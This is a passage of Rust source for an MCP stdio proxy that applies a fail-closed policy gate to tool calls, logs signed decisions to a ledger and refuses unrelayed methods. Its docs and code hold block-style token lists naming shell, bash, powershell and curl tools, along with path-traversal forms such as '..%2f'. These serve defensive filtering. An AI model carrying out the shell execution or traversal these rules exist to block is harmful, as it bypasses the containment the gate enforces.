//! `qat proxy` — a stdio JSON-RPC 2.0 MCP firewall with a T0 policy gate.
//!
//! The proxy spawns a local MCP server command, forwards newline-delimited
//! JSON-RPC from the agent to the server unchanged, and intercepts exactly one
//! method: `tools/call`. Every tool call is mapped to a `(action, target)` pair
//! and decided by [`qat_brain::decide`]. Only a T0 verdict of `allow` is
//! forwarded; `deny` and `review` both become a JSON-RPC error with code
//! `-32001` and are **not** sent to the server. Every decision is appended to
//! the signed QAT ledger as an `operator_decision` node with `observed`
//! evidence, and an optional signed `.qat-proof` is exported and offline
//! verified at exit.
//!
//! Raw tool arguments are never persisted in the ledger: each record commits
//! to the canonical JSON arguments with a BLAKE3 + SHA-256 [`ContentDigest`]
//! (see [`crate::digest`]). URL query strings and fragments are removed from
//! evidence references before they are stored.
//!
//! # Honesty
//!
//! This is a **stdio JSON-RPC policy gate**, not syscall-level interception.
//! It cannot see or stop anything the MCP server does outside the tool calls
//! that pass through this pipe: no network namespaces, no file sandboxes, no
//! eBPF. Tools that are allowed can still perform whatever their own code
//! does. The gate is a real, fail-closed policy decision on each `tools/call`.
//!
//! # `--auto-scope` policy (T0, fail-closed)
//!
//! * `allowed_operations = ["read", "list", "recon"]`
//! * `allowed_domains = ["localhost", "*.workspace.qat"]`
//! * `allowed_cidrs = ["127.0.0.1/32", "::1/128"]`
//! * `evidence = "observed"` for every call; `risk` is low/medium/high by class.
//!
//! Targets are extracted from the call arguments:
//!
//! * `path`-like keys (`path`, `file`, `dir`, `cwd`, ...) are resolved against
//!   the workspace root (`--workspace`, default cwd) with symlink-aware
//!   canonicalisation. A path inside the workspace maps to the deterministic
//!   pseudo-domain `ws-<blake3(relative path)>.workspace.qat`; a path that
//!   escapes (absolute, `..`, or a symlink) maps to
//!   `escape-<blake3(absolute path)>.outside.qat`, which no grant covers, so
//!   the brain denies it. The real path is bound into the decision hash via
//!   `evidence_refs`.
//! * `url`/`host`-like keys are reduced to their hostname (scheme, userinfo
//!   and port stripped) and used as the brain target. Only `localhost` and
//!   loopback IPs are covered by the auto-scope grants.
//! * Hardening: traversal and percent-encoded forms (`../`, `..%2f`, `..%5c`,
//!   double encoding) are decoded up to four times and refused if any form
//!   escapes; non-ASCII path arguments are refused; every path/url/host-like
//!   key and alias (`path`, `filePath`, `file_path`, `url`, `callback`,
//!   `host`, ...) at any nesting depth is validated, and disagreeing targets
//!   deny the call; network hosts under `*.workspace.qat` are refused because
//!   the pseudo-domain is reserved for path targets; `tools/call` is matched
//!   trimmed and case-insensitively; JSON-RPC batches are refused whole.
//!
//! Tool names map to operations by token (snake_case and camelCase):
//!
//! * write/create/edit/patch/append/upload/put/rename/move/mkdir/touch/save/...
//!   → `write`; delete/remove/unlink/rm/... → `delete`;
//!   exec/run/shell/bash/cmd/command/powershell/terminal/spawn/... → `execute`
//! * fetch/http/https/web/browse/url/curl/download/request/... → `recon`
//! * list/ls/dir/glob/find/search/grep/... → `list`
//! * read/get/cat/view/open/load/inspect/stat/head/tail/... → `read`
//! * anything else → `mcp.<tool>` (unclassified, never in the auto grants)
//!
//! T0 never auto-allows destructive or unclassified operations, so
//! `write`/`delete`/`execute` and unknown tools are blocked under auto-scope
//! even when their target is inside the workspace. Without `--auto-scope` (and
//! without `--scope-grant`) no scope is supplied at all: the brain's
//! default-deny path blocks every `tools/call`, while `initialize`,
//! `tools/list` and notifications are still relayed untouched.

use std::collections::BTreeMap;
use std::io::{BufRead, BufReader, ErrorKind, Read, Write};
use std::path::{Component, Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::Instant;

use anyhow::{anyhow, bail, Context, Result};
use clap::Args;
use qat_brain::{decide, Decision, DecisionRequest, ScopeRequest, Verdict};
use qat_core_lib::ledger::{EvidenceClass, LedgerNode, NodeDraft, NodeKind, SijillBundle};
use qat_core_lib::scope::{parse_scope_target, ActionRequest, CapabilityToken, ScopeEngine};
use qat_core_lib::QatRuntime;
use serde_json::{json, Value};
use uuid::Uuid;

use crate::capsule::CapsuleRule;
use crate::digest::{digest_bytes, digest_value};

/// JSON-RPC error code used for every QAT-blocked tool call.
pub const BLOCKED_ERROR_CODE: i64 = -32001;

/// Extra documentation rendered by `qat proxy --help` (after the options).
pub const PROXY_AFTER_HELP: &str = "\
AUTO-SCOPE POLICY (--auto-scope, T0 via qat-brain, fail-closed)
  allowed_operations : read, list, recon
  allowed_domains    : localhost, *.workspace.qat
  allowed_cidrs      : 127.0.0.1/32, ::1/128
  Tool-name tokens map to operations:
    write/create/edit/patch/append/upload/put/rename/move/mkdir/touch/save/... -> write
    delete/remove/unlink/rm/rmdir/...                                         -> delete
    exec/execute/run/shell/bash/cmd/command/powershell/terminal/spawn/...     -> execute
    fetch/http/https/web/browse/url/curl/download/request/...                 -> recon
    list/ls/dir/glob/find/search/grep/...                                     -> list
    read/get/cat/view/open/load/inspect/stat/head/tail/...                    -> read
    anything else                                                             -> mcp.<tool>
  Path arguments are resolved against --workspace (default: current directory).
  A file inside the workspace becomes target ws-<blake3>.workspace.qat; a path
  that escapes the workspace (absolute path, '..', or symlink) becomes
  escape-<blake3>.outside.qat and is denied. URL/host arguments are reduced to
  their hostname; only localhost and loopback IPs are in scope.
  Hardening: traversal and percent-encoded forms (../, ..%2f, ..%5c, double
  encoding) are decoded up to four times and refused if any form escapes;
  non-ASCII path arguments are refused; every path/url/host-like key and alias
  (path, filePath, file_path, url, callback, host, ...) at any nesting depth
  is validated, and disagreeing targets deny the call; network hosts under
  *.workspace.qat are refused (that pseudo-domain is reserved for path
  targets). tools/call is matched trimmed and case-insensitively.
  FAIL-CLOSED JSON-RPC: a line that is not valid JSON is answered with a
  JSON-RPC -32700 error and is NOT forwarded. Non-object values, JSON-RPC
  batches, and objects that are not JSON-RPC 2.0 requests with a string method
  are refused whole. Only initialize, tools/list, ping, notifications, and
  tools/call are relayed; every other method — including resources/read,
  resources/list, prompts/get, prompts/list, completion/* and
  sampling/createMessage — is denied with -32001 by default.
  T0 never auto-allows destructive or unclassified operations, so write,
  delete, execute and unknown tools are blocked even inside the workspace.
  Only verdict 'allow' is forwarded. Verdicts 'deny' and 'review' are both
  blocked with JSON-RPC error -32001 and never reach the MCP server.

SCOPE GRANTS
  --scope-grant FILE reads {allowed_operations, allowed_domains, allowed_cidrs}
  (qat-brain ScopeRequest JSON). It overrides --auto-scope; workspace path
  targets and the ws/escape pseudo-domains are still used. Without
  --auto-scope and without --scope-grant the proxy supplies no scope at all,
  so qat-brain default-deny blocks every tools/call.
  --scope-grant FILE also accepts a signed qat-scope token file; it is then
  verified and applied exactly like --scope-token (over --auto-scope).

  --scope-token FILE adds a REAL Ed25519-signed qat-scope capability token
  (minted with `qat scope mint` under the SAME QAT_HOME as the proxy `--home`,
  e.g. `--operation mcp:read --operation mcp:list ...`). The token is verified
  against the QAT home's
  scope issuer key, its TTL, and the home's revocation tombstones; every
  allowed tools/call must then be authorized as mcp:<action> on the mapped
  target. The token id is written to the ledger and committed into the
  decision hash. A tampered, wrong-issuer, revoked, or expired token is
  refused at startup. --scope-token alone implies --auto-scope for the inline
  T0 layer; it can only narrow that layer, never widen it.

EVIDENCE
  Each tools/call decision (allow, deny or review) appends one signed
  operator_decision node with observed evidence to the ledger under --home.
  Raw arguments are committed with BLAKE3 + SHA-256 digests, never stored
  verbatim. After relayed child responses a signed operator_decision node with
  record_type=tool_result commits the response digest, status and JSON-RPC id
  (correlated best-effort by id; absence of a result node proves nothing).
  --proof-out writes a signed, offline-verifiable .qat-proof at exit.

EXAMPLES
  qat proxy --auto-scope -- python ./my_mcp_server.py
  qat proxy --auto-scope --workspace . --home .qat \\
      --proof-out session.qat-proof -- npx -y some-mcp-server
  qat proxy --mcp --auto-scope -- python ./my_mcp_server.py
  qat proxy -- python ./my_mcp_server.py     # no scope => default-deny

This is a stdio JSON-RPC 2.0 policy gate, NOT syscall-level interception.";

/// Arguments for `qat proxy`.
#[derive(Debug, Args, Clone)]
pub struct ProxyArgs {
    /// Accepted for compatibility with `qat proxy --mcp`; the proxy is always MCP stdio.
    #[arg(long)]
    pub mcp: bool,
    /// Build the in-memory workspace policy (read/list/recon, localhost only) instead of denying all tool calls.
    #[arg(long)]
    pub auto_scope: bool,
    /// Workspace root for file-path containment and ws-<blake3> target binding (default: current directory).
    #[arg(long, value_name = "DIR")]
    pub workspace: Option<PathBuf>,
    /// QAT home for the signed ledger, keys and proofs (default: QAT_HOME or ~/.qat).
    #[arg(long, value_name = "DIR", env = "QAT_HOME")]
    pub home: Option<PathBuf>,
    /// Write a signed, offline-verifiable .qat-proof for this session to FILE at exit.
    #[arg(long, value_name = "FILE")]
    pub proof_out: Option<PathBuf>,
    /// Scope grant file: either an inline qat-brain ScopeRequest JSON
    /// {allowed_operations, allowed_domains, allowed_cidrs} (unsigned; overrides
    /// --auto-scope), or a real Ed25519-signed `qat-scope` token file (verified
    /// like --scope-token and layered over --auto-scope).
    #[arg(long, value_name = "FILE")]
    pub scope_grant: Option<PathBuf>,
    /// Verified Ed25519-signed `qat-scope` capability token file. It is an
    /// ADDITIONAL layer over the inline T0 scope: every allowed tools/call must
    /// also be authorized by this token (signature, issuer, TTL and revocation
    /// are checked against the QAT home's scope issuer key). Implies
    /// --auto-scope when neither --auto-scope nor --scope-grant is given.
    #[arg(long, value_name = "FILE")]
    pub scope_token: Option<PathBuf>,
    /// MCP server command line; everything after `--` is passed to it verbatim.
    #[arg(
        value_name = "CMD",
        required = true,
        trailing_var_arg = true,
        allow_hyphen_values = true
    )]
    pub command: Vec<String>,
}

/// Verified signed proof written at proxy exit.
#[derive(Debug, Clone)]
pub struct ProxyProof {
    /// Where the `.qat-proof` was written.
    pub path: PathBuf,
    /// Signed ledger head (BLAKE3 record id) at exit.
    pub head: String,
    /// Number of ledger records sealed by the proof.
    pub records: usize,
    /// True when the written file re-parsed and verified offline.
    pub verified: bool,
}

/// What one proxy run did; returned by [`run_proxy`].
#[derive(Debug, Clone)]
pub struct ProxyReport {
    /// Opaque session id recorded in every ledger node.
    pub session_id: String,
    /// Exit code of the wrapped MCP server (0 when it exited cleanly).
    pub exit_code: i32,
    /// Number of `tools/call` decisions made.
    pub decisions: usize,
    /// Calls forwarded to the server (T0 allow).
    pub allowed: usize,
    /// Calls blocked with JSON-RPC error -32001 (T0 deny or review).
    pub blocked: usize,
    /// Signed proof when `--proof-out` was requested.
    pub proof: Option<ProxyProof>,
    /// Ledger records at session end.
    pub ledger_records: usize,
    /// Ledger head at session end.
    pub ledger_head: Option<String>,
    /// Bytes of child stderr captured (and relayed to our stderr).
    pub child_stderr_bytes: usize,
    /// Signed `tool_result` records appended for relayed child responses.
    pub result_records: usize,
    /// Non-`tools/call` MCP methods or malformed frames denied by the gate.
    pub other_blocked: usize,
}

/// One forwarded `tools/call` awaiting its child response for result evidence.
#[derive(Debug, Clone)]
struct ForwardedCall {
    call_index: usize,
    tool: String,
    decision_hash: String,
    decision_node: Option<String>,
}

/// A built policy gate: workspace root + optional inline scope.
#[derive(Debug, Clone)]
pub struct Gate {
    scope: Option<ScopeRequest>,
    policy: &'static str,
    workspace_root: PathBuf,
    capsule_rules: Vec<CapsuleRule>,
    signed_scope: Option<SignedScope>,
}

impl Gate {
    fn new(workspace: &Path, scope: Option<ScopeRequest>, policy: &'static str) -> Result<Self> {
        let root = std::fs::canonicalize(workspace).with_context(|| {
            format!(
                "resolving workspace {} (pass --workspace with an existing directory)",
                workspace.display()
            )
        })?;
        if !root.is_dir() {
            bail!("workspace {} is not a directory", root.display());
        }
        Ok(Self {
            scope,
            policy,
            workspace_root: root,
            capsule_rules: Vec::new(),
            signed_scope: None,
        })
    }

    /// Build the automatic workspace policy (see the module docs).
    pub fn auto(workspace: &Path) -> Result<Self> {
        Self::new(workspace, Some(auto_scope()), "auto-scope")
    }

    /// Build a gate from an explicit [`ScopeRequest`] grant; the workspace
    /// root still bounds path targets.
    pub fn with_scope(workspace: &Path, scope: ScopeRequest) -> Result<Self> {
        Self::new(workspace, Some(scope), "scope-grant")
    }

    /// Build a gate with no scope at all: every `tools/call` is default-denied.
    pub fn deny_all(workspace: &Path) -> Result<Self> {
        Self::new(workspace, None, "default-deny")
    }

    /// Human-readable policy label recorded in ledger attributes.
    pub fn policy_label(&self) -> &'static str {
        self.policy
    }

    /// Canonical workspace root used for path containment.
    pub fn workspace_root(&self) -> &Path {
        &self.workspace_root
    }

    /// Layer verified immunity-capsule deny rules over the T0 gate. A matching
    /// call is blocked even when the T0 gate would allow it.
    pub fn with_capsule_rules(mut self, rules: Vec<CapsuleRule>) -> Self {
        self.capsule_rules = rules;
        self
    }

    /// Layer a verified, Ed25519-signed `qat-scope` capability token over the
    /// inline T0 scope. Even when T0 says `allow`, the call is denied unless the
    /// signed token authorizes `mcp:<action>` on the mapped target.
    pub fn with_signed_scope(mut self, signed: SignedScope) -> Self {
        self.signed_scope = Some(signed);
        self
    }

    /// Decide one `tools/call` by mapping it to a T0 `(action, target)` request.
    pub fn evaluate(&self, tool: &str, arguments: &Value) -> GateOutcome {
        let started = Instant::now();
        let mapped = map_tool_call(
            &self.workspace_root,
            tool,
            arguments,
            self.policy == "auto-scope",
        );
        let tool = tool.trim().to_string();

        let mut attributes = BTreeMap::new();
        attributes.insert("tool".to_string(), json!(tool));
        attributes.insert("mcp_method".to_string(), json!("tools/call"));
        attributes.insert("intercept".to_string(), json!("stdio-json-rpc-policy-gate"));
        attributes.insert("policy".to_string(), json!(self.policy));

        let request = DecisionRequest {
            action: mapped.action.clone(),
            target: mapped.target.clone(),
            scope: self.scope.clone(),
            evidence: Some("observed".to_string()),
            risk: Some(mapped.risk.to_string()),
            operator_decision: None,
            attributes,
            evidence_refs: mapped.evidence_refs.clone(),
        };
        let mut decision = decide(&request);
        let mut scope_token_id: Option<String> = None;
        let mut signed_scope_ran = false;
        if let Some(signed) = &self.signed_scope {
            signed_scope_ran = true;
            if decision.verdict == Verdict::Allow {
                match signed.authorize(mapped.action.as_deref(), mapped.target.as_deref()) {
                    Ok(()) => {
                        scope_token_id = Some(signed.token_id().to_string());
                        // Commit the token id into the decision hash via the
                        // hashed evidence_refs field.
                        decision
                            .evidence_refs
                            .push(format!("qat-scope-token:{}", signed.token_id()));
                        decision.decision_hash = decision.compute_hash();
                    }
                    Err(reason) => {
                        decision.verdict = Verdict::Deny;
                        decision.reasons.insert(
                            0,
                            format!("qat-scope signed token denied the call: {reason}"),
                        );
                        decision.decision_hash = decision.compute_hash();
                    }
                }
            }
        }
        let latency_us = started.elapsed().as_micros() as u64;
        let capsule_rule = self
            .capsule_rules
            .iter()
            .find(|rule| rule.matches(&tool, mapped.target.as_deref()))
            .cloned();
        let blocked = !matches!(decision.verdict, Verdict::Allow) || capsule_rule.is_some();

        let evidence_refs = decision.evidence_refs.clone();
        GateOutcome {
            tool,
            arguments: arguments.clone(),
            action: mapped.action,
            target: mapped.target,
            decision,
            latency_us,
            blocked,
            policy: self.policy,
            evidence_refs,
            capsule_rule,
            scope_token_id,
            signed_scope_ran,
        }
    }

    /// Build an outcome that is always denied regardless of the inline or
    /// signed scope: used for malformed JSON-RPC and for MCP methods the proxy
    /// does not relay. The T0 decision is forced to `deny` and re-hashed over
    /// its reasons so the denial is reproducible from the signed ledger.
    fn forced_deny(&self, tool: &str, arguments: &Value, reason: String) -> GateOutcome {
        let mut outcome = self.evaluate(tool, arguments);
        outcome.tool = tool.to_string();
        outcome.blocked = true;
        outcome.decision.verdict = Verdict::Deny;
        outcome.decision.reasons.insert(0, reason);
        outcome.decision.decision_hash = outcome.decision.compute_hash();
        outcome
    }
}

/// A verified Ed25519-signed `qat-scope` capability token loaded for this proxy
/// run (see [`load_signed_scope`]). Verification reuses the same
/// [`ScopeEngine`] path as `qat wargame` and `qat scope check`: the token must
/// be signed by this QAT home's scope issuer key, be inside its TTL, and not
/// be revoked. The token id is recorded in the signed ledger and committed
/// into the decision hash.
#[derive(Clone)]
pub struct SignedScope {
    inner: Arc<SignedScopeInner>,
}

struct SignedScopeInner {
    engine: ScopeEngine,
    token_id: String,
    expires_at_us: i64,
    staging_dir: PathBuf,
}

impl std::fmt::Debug for SignedScope {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("SignedScope")
            .field("token_id", &self.inner.token_id)
            .field("expires_at_us", &self.inner.expires_at_us)
            .finish()
    }
}

impl Drop for SignedScopeInner {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.staging_dir);
    }
}

impl SignedScope {
    /// Token id that authorizes calls under this signed layer.
    pub fn token_id(&self) -> &str {
        &self.inner.token_id
    }

    /// Exclusive expiry instant (Unix microseconds) of the signed token.
    pub fn expires_at_us(&self) -> i64 {
        self.inner.expires_at_us
    }

    /// Authorize `mcp:<action>` on the mapped target with the signed token.
    /// Re-checks signature/issuer, TTL and revocation on every call.
    fn authorize(
        &self,
        action: Option<&str>,
        target: Option<&str>,
    ) -> std::result::Result<(), String> {
        let action = action.ok_or_else(|| "no action was mapped".to_string())?;
        let target = target.ok_or_else(|| "no target was mapped".to_string())?;
        let parsed = parse_scope_target(target).map_err(|error| error.to_string())?;
        self.inner
            .engine
            .authorize(ActionRequest {
                operation: format!("mcp:{action}"),
                target: parsed,
            })
            .map(|_| ())
            .map_err(|denied| denied.reason)
    }
}

/// Load and verify a signed `qat-scope` token file for the proxy.
///
/// The token signature is checked against the scope issuer key in
/// `<home>/keys` (the same issuer that `qat scope mint --home <home>` writes),
/// and revocation tombstones from that home are honoured. The supplied token
/// is staged in a private temporary directory so it is never copied into
/// `<home>/scopes`; the staging directory is removed when the gate is dropped.
/// Fails closed on a tampered token, wrong issuer, revoked token or an expired
/// / not-yet-valid token.
pub fn load_signed_scope(home: &Path, token_path: &Path) -> Result<SignedScope> {
    let raw = std::fs::read_to_string(token_path)
        .with_context(|| format!("reading qat-scope token {}", token_path.display()))?;
    let token: CapabilityToken = serde_json::from_str(&raw)
        .with_context(|| format!("parsing qat-scope token {}", token_path.display()))?;
    let key_dir = home.join("keys");
    let staging_dir =
        std::env::temp_dir().join(format!("qat-proxy-signed-scope-{}", Uuid::new_v4()));
    std::fs::create_dir_all(&staging_dir).with_context(|| {
        format!(
            "creating staging directory {} for the signed scope token",
            staging_dir.display()
        )
    })?;
    let staged = staging_dir.join(format!("{}.qat-scope", token.id));
    if let Err(error) = std::fs::write(&staged, &raw) {
        let _ = std::fs::remove_dir_all(&staging_dir);
        return Err(error).with_context(|| format!("staging token at {}", staged.display()));
    }
    let engine = match ScopeEngine::open(&key_dir, &staging_dir) {
        Ok(engine) => engine,
        Err(error) => {
            let _ = std::fs::remove_dir_all(&staging_dir);
            bail!(
                "opening the qat-scope issuer key under {}: {error}",
                key_dir.display()
            );
        }
    };
    let authentic = match engine.tokens() {
        Ok(tokens) => tokens,
        Err(error) => {
            let _ = std::fs::remove_dir_all(&staging_dir);
            bail!("reading the qat-scope token store: {error}");
        }
    };
    if !authentic.iter().any(|candidate| candidate.id == token.id) {
        let _ = std::fs::remove_dir_all(&staging_dir);
        bail!(
            "qat-scope token {} rejected: signature is invalid, it was issued by a different scope issuer than {}, or it was revoked (mint the token with `qat scope mint` under the same QAT_HOME as the proxy `--home`)",
            token.id,
            engine.public_key_hex()
        );
    }
    let now_us = chrono::Utc::now().timestamp_micros();
    if now_us < token.not_before_us {
        let _ = std::fs::remove_dir_all(&staging_dir);
        bail!(
            "qat-scope token {} is not valid yet (not_before_us {})",
            token.id,
            token.not_before_us
        );
    }
    if now_us >= token.expires_at_us {
        let _ = std::fs::remove_dir_all(&staging_dir);
        bail!(
            "qat-scope token {} expired at {} (now {})",
            token.id,
            token.expires_at_us,
            now_us
        );
    }
    Ok(SignedScope {
        inner: Arc::new(SignedScopeInner {
            engine,
            token_id: token.id,
            expires_at_us: token.expires_at_us,
            staging_dir,
        }),
    })
}

/// The in-memory auto-scope grant. Clearly read/list/recon only; default-deny
/// everything else.
pub fn auto_scope() -> ScopeRequest {
    ScopeRequest {
        allowed_cidrs: vec!["127.0.0.1/32".to_string(), "::1/128".to_string()],
        allowed_domains: vec!["localhost".to_string(), "*.workspace.qat".to_string()],
        allowed_operations: vec!["read".to_string(), "list".to_string(), "recon".to_string()],
    }
}

/// One decided `tools/call`: the mapped request, the T0 decision and evidence.
#[derive(Debug, Clone)]
pub struct GateOutcome {
    /// Tool name from `params.name` (empty when absent).
    pub tool: String,
    /// Raw `params.arguments` value (only ever committed as a digest).
    pub arguments: Value,
    /// Mapped T0 action, or `None` when the tool name was missing.
    pub action: Option<String>,
    /// Extracted target (path pseudo-domain, URL host, loopback IP) or `None`.
    pub target: Option<String>,
    /// T0 decision from `qat_brain::decide`.
    pub decision: Decision,
    /// Time spent mapping + deciding, in microseconds.
    pub latency_us: u64,
    /// True unless the T0 verdict is exactly `allow` (`deny` and `review` block).
    pub blocked: bool,
    /// Policy label (`auto-scope`, `scope-grant`, `default-deny`).
    pub policy: &'static str,
    /// Evidence references bound into the decision hash.
    pub evidence_refs: Vec<String>,
    /// Applied immunity-capsule deny rule that blocked this call, if any.
    pub capsule_rule: Option<CapsuleRule>,
    /// Token id of the signed `qat-scope` token that authorized this call, when
    /// the signed layer ran and allowed it.
    pub scope_token_id: Option<String>,
    /// True when an Ed25519-signed `qat-scope` token layer was evaluated for
    /// this call (allowed or denied).
    pub signed_scope_ran: bool,
}

impl GateOutcome {
    /// The verdict the proxy acts on: T0's verdict, or `deny` when a layered
    /// immunity-capsule rule blocked an otherwise-allowed call.
    pub fn effective_verdict(&self) -> &'static str {
        if self.capsule_rule.is_some() {
            "deny"
        } else {
            self.decision.verdict.as_str()
        }
    }

    /// T0 reasons plus the capsule reason when a capsule rule fired.
    pub fn effective_reasons(&self) -> Vec<String> {
        let mut reasons = self.decision.reasons.clone();
        if let Some(rule) = &self.capsule_rule {
            reasons.push(format!("immunity-capsule: {}", rule.describe()));
        }
        reasons
    }

    /// The first reason that actually blocks (or forces review) the call.
    pub fn blocking_summary(&self) -> String {
        if let Some(rule) = &self.capsule_rule {
            return format!("immunity capsule deny rule — {}", rule.describe());
        }
        let reasons = &self.decision.reasons;
        let primary = match self.decision.verdict {
            Verdict::Deny => reasons
                .iter()
                .find(|reason| {
                    reason.starts_with("default-deny:") || reason.starts_with("invalid:")
                })
                .or_else(|| {
                    reasons
                        .iter()
                        .find(|reason| reason.starts_with("scope:") && reason.contains("not "))
                })
                .or_else(|| {
                    reasons
                        .iter()
                        .find(|reason| reason.starts_with("operation:") && reason.contains("never"))
                })
                .or_else(|| reasons.first()),
            Verdict::Review => reasons
                .iter()
                .find(|reason| {
                    reason.starts_with("operation:")
                        || reason.starts_with("risk:")
                        || reason.starts_with("evidence:")
                        || reason.starts_with("attributes.")
                })
                .or_else(|| reasons.first()),
            Verdict::Allow => reasons.first(),
        };
        truncate_chars(primary.map(String::as_str).unwrap_or("default-deny"), 320)
    }

    /// JSON-RPC error message; always starts with `QAT blocked: `.
    pub fn blocking_message(&self) -> String {
        if self.capsule_rule.is_some() {
            return format!(
                "QAT blocked: denied by immunity capsule — {}",
                self.blocking_summary()
            );
        }
        let label = match self.decision.verdict {
            Verdict::Deny => "denied",
            Verdict::Review => "review required",
            Verdict::Allow => "allowed",
        };
        format!("QAT blocked: {label} — {}", self.blocking_summary())
    }

    /// Build the JSON-RPC 2.0 error object returned to the agent for a blocked call.
    pub fn rpc_error(&self, id: &Value) -> Value {
        let mut data = json!({
            "decision_hash": self.decision.decision_hash,
            "verdict": self.effective_verdict(),
            "tier": self.decision.tier,
            "policy_version": self.decision.policy_version,
            "reasons": self.effective_reasons(),
            "tool": self.tool,
            "action": self.action,
            "target": self.target,
            "policy": self.policy,
            "evidence_refs": self.evidence_refs,
        });
        if let Some(rule) = &self.capsule_rule {
            data["capsule_blocked"] = json!(true);
            data["capsule_rule"] = json!(rule);
            data["t0_verdict"] = json!(self.decision.verdict.as_str());
        }
        json!({
            "jsonrpc": "2.0",
            "id": id,
            "error": {
                "code": BLOCKED_ERROR_CODE,
                "message": self.blocking_message(),
                "data": data,
            }
        })
    }
}

/// Extract `params.name` / `params.arguments` from a `tools/call` message and
/// decide it. Shared by the proxy loop and the `qat demo` scenario so both use
/// exactly the same mapping + T0 path.
pub fn evaluate_tool_call(gate: &Gate, message: &Value) -> GateOutcome {
    let params = message.get("params");
    let tool = params
        .and_then(|params| params.get("name"))
        .and_then(Value::as_str)
        .unwrap_or("");
    let arguments = params
        .and_then(|params| params.get("arguments"))
        .cloned()
        .unwrap_or(Value::Null);
    gate.evaluate(tool, &arguments)
}

/// The result of screening one parsed agent message through the policy gate.
///
/// This is the single decision surface shared by the proxy loop and the
/// `qat wargame` red-vs-blue fuzzer: both call [`screen_message`].
#[derive(Debug, Clone)]
pub enum Screen {
    /// Forward the message to the child. `Some(outcome)` means it was a
    /// `tools/call` that the T0 gate allowed (and should be recorded);
    /// `None` means it was not a gated request (initialize, list, ...).
    Forward(Option<GateOutcome>),
    /// Never forward the message. Reply with `response`, record `outcome` in
    /// the signed ledger, and log `note` on stderr.
    Blocked {
        /// The T0 denial (or the synthetic denial for a JSON-RPC batch).
        outcome: GateOutcome,
        /// Ready-to-send JSON-RPC error response.
        response: Value,
        /// Human-readable one-line diagnostic.
        note: String,
    },
}

/// The only MCP methods the proxy relays without gating. Everything else is
/// default-denied: MCP servers expose file, prompt and sampling capabilities
/// through other methods (`resources/read`, `prompts/get`, `completion/*`,
/// `sampling/createMessage`, ...), so leaving them open would bypass the gate.
pub const RELAYED_MCP_METHODS: &[&str] = &[
    "initialize",
    "tools/list",
    "ping",
    "notifications/initialized",
    "notifications/cancelled",
    "notifications/roots/list_changed",
];

fn normalized_method(method: &str) -> String {
    method
        .trim_matches(|ch: char| ch.is_whitespace() || ch.is_control())
        .to_ascii_lowercase()
}

/// Screen one parsed JSON-RPC message through the proxy's policy gate.
///
/// * `tools/call` (matched trimmed and case-insensitively, so `Tools/Call` or
///   `" tools/call "` cannot slip past a naive exact-string check) is decided
///   with [`evaluate_tool_call`]; only T0 `allow` (and, when configured, a
///   matching signed `qat-scope` token) is forwarded.
/// * Only [`RELAYED_MCP_METHODS`] pass untouched. Every other method —
///   including `resources/read`, `resources/list`, `prompts/get`,
///   `completion/complete` and `sampling/createMessage` — is denied.
/// * JSON-RPC batches (arrays), non-object values, and objects that are not
///   JSON-RPC 2.0 requests with a string `method` are refused whole.
pub fn screen_message(gate: &Gate, value: &Value) -> Screen {
    match value {
        Value::Object(object) => {
            let id = object.get("id").cloned().unwrap_or(Value::Null);
            let is_v2 = object.get("jsonrpc").and_then(Value::as_str) == Some("2.0");
            let method = object.get("method").and_then(Value::as_str);
            let params = object.get("params").cloned().unwrap_or(Value::Null);
            let Some(method) = method.filter(|_| is_v2) else {
                let outcome = gate.forced_deny(
                    "<invalid-json-rpc>",
                    &params,
                    "json-rpc: message is not a JSON-RPC 2.0 request with a string method; not forwarded".to_string(),
                );
                let response = outcome.rpc_error(&id);
                let note = format!(
                    "blocked malformed JSON-RPC request decision={}",
                    outcome.decision.decision_hash
                );
                return Screen::Blocked {
                    outcome,
                    response,
                    note,
                };
            };
            let normalized = normalized_method(method);
            if normalized == "tools/call" {
                let outcome = evaluate_tool_call(gate, value);
                if !outcome.blocked {
                    return Screen::Forward(Some(outcome));
                }
                let response = outcome.rpc_error(&id);
                let note = format!(
                    "blocked tools/call `{}` verdict={} decision={}",
                    tool_label(&outcome.tool),
                    outcome.decision.verdict.as_str(),
                    outcome.decision.decision_hash
                );
                return Screen::Blocked {
                    outcome,
                    response,
                    note,
                };
            }
            if RELAYED_MCP_METHODS
                .iter()
                .any(|allowed| *allowed == normalized)
            {
                return Screen::Forward(None);
            }
            let outcome = gate.forced_deny(
                method,
                &params,
                format!(
                    "method: `{method}` is not relayed by qat proxy (default-deny; only initialize, tools/list, ping, tools/call and notifications are allowed)"
                ),
            );
            let response = outcome.rpc_error(&id);
            let note = format!(
                "blocked MCP method `{}` decision={}",
                truncate_chars(method, 64),
                outcome.decision.decision_hash
            );
            Screen::Blocked {
                outcome,
                response,
                note,
            }
        }
        Value::Array(_) => {
            // Fail closed on JSON-RPC batches: a batch could smuggle a
            // tools/call past a naive per-line gate. One denial is recorded so
            // the attempt is still signed evidence.
            let outcome = gate.evaluate("<jsonrpc-batch>", &Value::Null);
            let response = batch_error_response(&outcome);
            let note = format!(
                "blocked JSON-RPC batch (batches are not supported) decision={}",
                outcome.decision.decision_hash
            );
            Screen::Blocked {
                outcome,
                response,
                note,
            }
        }
        _ => {
            let outcome = gate.forced_deny(
                "<non-object-json-rpc>",
                &Value::Null,
                "json-rpc: message is not a JSON object; not forwarded".to_string(),
            );
            let response = outcome.rpc_error(&Value::Null);
            let note = format!(
                "blocked non-object JSON-RPC message decision={}",
                outcome.decision.decision_hash
            );
            Screen::Blocked {
                outcome,
                response,
                note,
            }
        }
    }
}

/// Append one signed, observed `operator_decision` ledger node for a decision.
///
/// `parent` chains decision nodes within a session; `created_at_us` is `None`
/// for real timestamps (monotonic with the ledger head). Raw arguments are
/// never stored: the node carries an `arguments_digest` (canonical BLAKE3 +
/// SHA-256) instead.
#[allow(clippy::too_many_arguments)]
pub fn append_decision_record(
    runtime: &QatRuntime,
    session_id: &str,
    call_index: usize,
    outcome: &GateOutcome,
    parent: Option<&str>,
    created_at_us: Option<i64>,
) -> Result<LedgerNode> {
    let mut attributes = BTreeMap::new();
    attributes.insert("component".to_string(), json!("qat-proxy"));
    attributes.insert("intercept".to_string(), json!("stdio-json-rpc-policy-gate"));
    attributes.insert("session_id".to_string(), json!(session_id));
    attributes.insert("call_index".to_string(), json!(call_index));
    attributes.insert("tool".to_string(), json!(outcome.tool));
